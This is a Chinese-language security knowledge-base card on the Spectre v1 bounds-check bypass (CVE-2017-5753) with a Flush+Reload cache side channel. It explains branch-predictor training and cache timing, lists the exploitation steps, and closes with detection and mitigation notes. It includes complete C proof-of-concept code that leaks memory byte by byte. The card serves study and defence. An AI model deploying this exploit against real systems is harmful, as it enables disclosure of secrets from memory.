---
id: crypto-side-channel-spectre-v1-bounds-check-flush-reload-array2-read
title: Spectre v1 边界检查绕过投机执行 + Flush+Reload 侧信道：训练分支预测让 array1[x] 越界投机读，经 array2[secret*512] 缓存行与 __rdtscp 测时逐字节还原内存
type: scenario
domain: crypto
path: crypto/side-channel
technique: spectre-v1-bounds-check-bypass-flush-reload-userland-read
tags:
- crypto
- side-channel
- spectre
- cve-2017-5753
- speculative-execution
- flush-reload
- cache-timing
- branch-prediction
- microarchitecture
cve:
- CVE-2017-5753
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1483
  verified_at: '2026-12-21T17:50:42+08:00'
  notes: 已对照原文与全部6张图核对：victim_function(array1_size=16、array2[256*512]、array1[x]*512)、999轮tries、j=29..0 以 j%6 bit-twiddling 训练5次+攻击1次、mix_i=((i*167)+13)&255、CACHE_HIT_THRESHOLD=80、results[j]>=2*results[k]+5 判定、main 中 malicious_x=(size_t)(secret-(char*)array1)、len=40 与原文图一致（正文已按图修正：tries 内为30次调用共5组训练/攻击，array2 flush 在 tries 开头、array1_size flush 在 j 循环内；原文示例文字写 *256 但 PoC 图为 *512）。CVE-2017-5753 为 Spectre v1（边界检查绕过）的公开映射、原文未写编号。dedup 复核：与同 CVE 的 eBPF 内核读卡及 v2/v4 卡机制、环境、PoC 均不同，--force 理由成立。未在本机复现。
url: /docs/crypto/side-channel/crypto-side-channel-spectre-v1-bounds-check-flush-reload-array2-read/
draft: false
kb_aliases:
- Spectre v1 攻击
- 边界检查绕过 投机执行
- Spectre flush+reload 读内存
- array1_size array2[array1[x]*512]
- CVE-2017-5753 用户态 PoC
- 投机执行 缓存侧信道 越界读
---

## 一句话结论

Spectre v1（边界检查绕过，CVE-2017-5753）利用 CPU 的分支预测与投机执行：受害代码 `if (x < array1_size) temp &= array2[array1[x] * 512];` 的边界判断依赖内存中的 `array1_size`，CPU 在读出该值前会按预测先执行分支体；先用合法下标反复调用把分支预测器训练为「进入分支」，再传入越界 `x = malicious_x`（目标地址相对 array1 的偏移），投机路径读出 `array1[x]` 并把 `array2[array1[x] * 512]` 的缓存行载入 Cache；再用 Flush+Reload 侧信道（`_mm_clflush` 刷掉 array2，遍历 256 个候选槽位以 `__rdtscp` 测时找命中项）得到数组下标即该地址的字节，逐字节（原文 len=40）还原内存内容。

## 原理

- **投机执行窗口**：现代 CPU 对条件分支先预测方向并投机执行，猜错再回滚（原文用「检测点」比喻）。`victim_function(x)` 的 `x < array1_size` 必须先从内存读 `array1_size`，在读到之前 CPU 按训练出的预测结果执行分支体——即使 x 实际上越界。
- **越界读编码进 Cache**：`array1[x]` 的投机读取返回目标地址（`array1 + x`）处的字节，然后 `array2[该字节 * 512]` 被加载进缓存；乘以 512 = 64 字节 cache line × 8，使 256 个可能值的缓存行互不同行、不同 set。回滚不会撤销此次缓存加载。
- **训练与传送（bit-twiddling）**：每轮（tries 共 999 次）在 j=29→0 的 30 次调用中按「`training_x = tries % array1_size` 训练 5 次、再以 `malicious_x` 攻击 1 次」循环 5 组。原文用 `x = ((j % 6) - 1) & ~0xFFFF; x = (x | (x >> 16)); x = training_x ^ (x & (malicious_x ^ training_x));` 在 j（29→0）循环里按 `j % 6` 选择 x，全程无分支跳转，避免额外分支干扰预测器（j%6==0 时为 malicious_x，否则 training_x）。
- **Flush+Reload**：每轮 tries 开始时用 `_mm_clflush(&array2[i * 512])` 把 array2 的 256 条缓存行逐条刷出；j 循环内每次先 `_mm_clflush(&array1_size)` 让边界判断必须等内存读、拉宽投机窗口（其后 `for (volatile int z = 0; z < 100; z++) {}` 延时）。投机结束后遍历 i=0..255，测量读 `array2[mix_i * 512]` 的时间：命中缓存（`time2 <= CACHE_HIT_THRESHOLD`，原文 80）则 `results[mix_i]++`。命中项的 `mix_i` 就是 `array1[malicious_x]` 的字节值。
- **打乱顺序**：`mix_i = ((i * 167) + 13) & 255` 打乱遍历顺序防步长预测/预取干扰；并排除 `mix_i == array1[tries % array1_size]`（训练下标自身会被投机访问到的必然命中项）。
- **结果判定**：循环结束后取计数最高、次高的 j、k；`results[j] >= 2*results[k] + 5 || (results[j] == 2 && results[k] == 0)` 视为成功，`value[0] = (uint8_t)j`、`score[0] = results[j]`（次优给 value[1]/score[1] 作第二猜测）。`results[0] ^= junk` 防止代码被优化掉。
- **目标定位**：`malicious_x = (size_t)(secret - (char*)array1)`——目标地址减去 array1 基址就是 x；main 对 `len` 字节循环 `readMemoryByte(malicious_x++, value, score)`。
- **Cache 基础（原文背景）**：Cache 以 cache line 存取（该代 Intel 为 64 字节），16-Way Set Associative，低 6 位为 line 内偏移、中间位为 set 索引、高位为 tag；`unused1[64]`/`unused2[64]` 等填充用于避免 array1、array1_size、array2 落在同一 cache line 或同一 set。

## 触发条件

- 目标（或同进程）代码存在 Spectre v1 gadget：按内存中的值做边界检查后、以越界读结果作索引去访问第二个数组（如原文 `victim_function`），且攻击者可控制被传入的下标。
- 运行在存在投机执行且未对 Spectre v1 实施完整缓解（无 lfence/索引掩码等）的 CPU 上；原文为 PC 演示环境，未给具体 CPU 型号。
- 攻击者可在同一地址空间（原文演示）或可共享/可测时的内存上执行 clflush 与高精度计时（`__rdtscp`）。
- 目标字节所在地址已知（`malicious_x` 由目标地址减 array1 基址得出）。

## 利用步骤

1. 构造 victim 侧数据与函数（原文）：`unsigned int array1_size = 16; uint8_t unused1[64]; uint8_t array1[160] = {1..16}; uint8_t unused2[64]; uint8_t array2[256 * 512]; char *secret = "...";`，`victim_function(x){ if (x < array1_size) temp &= array2[array1[x] * 512]; }`。
2. 计算 `malicious_x = (size_t)(secret - (char*)array1)`，`len = 40`。
3. 逐字节调用 `readMemoryByte(malicious_x++, value, score)`。
4. `readMemoryByte` 循环 tries=999：先 flush array2 全部 256 条候选行；j 循环（29→0）中每次先 `_mm_clflush(&array1_size)`，再按 bit-twiddling 选 x 调 `victim_function(x)`（训练 5 次 + 传送 1 次，循环 5 组）。
5. 计时遍历 256 个 `mix_i`，`__rdtscp` 前后差值 ≤ 80 且非训练下标则计票。
6. 循环结束按最高/次高票数判成功，`value[0]` 即泄露字节，`score[0]` 为票数；最多给出两个候选。
7. 拼接 len 个字节，得到 secret 全文（原文示例为一句英文口令文本）。

## PoC

```c
/* victim code（原文图 02） */
unsigned int array1_size = 16;
uint8_t unused1[64];
uint8_t array1[160] = {1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16};
uint8_t unused2[64];
uint8_t array2[256 * 512];
char *secret = "The Magic Words are Squeamish Ossifrage.";
uint8_t temp = 0;
void victim_function(size_t x) {
    if (x < array1_size) {
        temp &= array2[array1[x] * 512];
    }
}
```

```c
/* readMemoryByte（原文图 03/04/05） */
#define CACHE_HIT_THRESHOLD (80)
void readMemoryByte(size_t malicious_x, uint8_t value[2], int score[2]) {
    static int results[256];
    int tries, i, j, k, mix_i, junk = 0;
    size_t training_x, x;
    register uint64_t time1, time2;
    volatile uint8_t *addr;
    for (i = 0; i < 256; i++) results[i] = 0;
    for (tries = 999; tries > 0; tries--) {
        for (i = 0; i < 256; i++)
            _mm_clflush(&array2[i * 512]);          /* flush all candidate lines */
        training_x = tries % array1_size;
        for (j = 29; j >= 0; j--) {
            _mm_clflush(&array1_size);
            for (volatile int z = 0; z < 100; z++) {}  /* delay */
            /* bit twiddling: x = malicious_x if j%6==0, else training_x (no branches) */
            x = ((j % 6) - 1) & ~0xFFFF;
            x = (x | (x >> 16));
            x = training_x ^ (x & (malicious_x ^ training_x));
            victim_function(x);
        }
        /* time reads, order mixed to prevent stride prediction */
        for (i = 0; i < 256; i++) {
            mix_i = ((i * 167) + 13) & 255;
            addr = &array2[mix_i * 512];
            time1 = __rdtscp(&junk);
            junk = *addr;
            time2 = __rdtscp(&junk) - time1;
            if (time2 <= CACHE_HIT_THRESHOLD && mix_i != array1[tries % array1_size])
                results[mix_i]++;
        }
        /* locate highest & second-highest results tallies in j/k */
        j = k = -1;
        for (i = 0; i < 256; i++) {
            if (j < 0 || results[i] >= results[j]) { k = j; j = i; }
            else if (k < 0 || results[i] >= results[k]) { k = i; }
        }
        if (results[j] >= (2 * results[k] + 5) || (results[j] == 2 && results[k] == 0))
            break;
    }
    results[0] ^= junk;
    value[0] = (uint8_t)j; score[0] = results[j];
    value[1] = (uint8_t)k; score[1] = results[k];
}
```

```c
/* main（原文图 01） */
size_t malicious_x = (size_t)(secret - (char*)array1);
int i, score[2], len = 40;
uint8_t value[2];
for (i = 0; i < sizeof(array2); i++) array2[i] = 1;  /* write to array2 so in RAM not zero pages */
while (--len >= 0) {
    printf("Reading at malicious_x = %p... ", (void*)malicious_x);
    readMemoryByte(malicious_x++, value, score);
    printf("%s: ", (score[0] >= 2 * score[1] ? "Success" : "Unclear"));
    printf("0x%02X='%c' score=%d ", value[0], (value[0] > 31 && value[0] < 127 ? value[0] : '?'), score[0]);
    if (score[1] > 0) printf("(second best: 0x%02X score=%d)", value[1], score[1]);
    printf("\n");
}
```

## 变体与关联

- 同族卡：[[crypto-side-channel-spectre-v1-ebpf-progmap-tailcall-kernel-read]]（Spectre v1 经 eBPF 读内核内存，CVE-2017-5753 的内核侧利用）；[[crypto-side-channel-spectre-v1-ebpf-pointer-alu-mask-gap-cve-2019-7308]]（eBPF v1 缓解不完整）；[[crypto-side-channel-spectre-v2-btb-poison-flush-reload]]（Spectre v2 跨进程）、[[crypto-side-channel-spectre-v4-ssb-ebpf-speculative-store-bypass-cve-2018-3639]]（v4）。
- 变体：编码方式可换 Prime+Probe/Evict+Time/Meltdown 式；跨进程/跨虚拟化可利用共享内存页；本卡为原文的用户态同进程演示（Spectre 论文附录 PoC 的解析）。
- 边界：需要未完全缓解的投机执行 CPU 与满足上述形态的 victim gadget；计时噪声需要多次尝试投票；原文未涉及跨地址空间利用与硬件缓解细节。

## 检测与防御

- 检测：同一进程高频执行 `clflush`/`_mm_clflush` 加 `rdtscp` 测时、反复以 256×512 步长数组访问的可疑行为；性能计数器/微架构事件监控（eBPF、perf）。
- 防御：在边界判断后插入 `lfence` 或使用索引掩码（`array_index_mask_nospec`）、编译选项屏蔽 Spectre v1 gadget；及时更新 CPU 微码与内核缓解；敏感数据与不可信代码隔离地址空间（进程隔离、浏览器站点隔离）；限制高精度计时器与 clflush（只能增加成本，不能根治）。
- 原文未给防御内容；以上为通用缓解（原文参考 Spectre 相关论文与资料，未展开）。
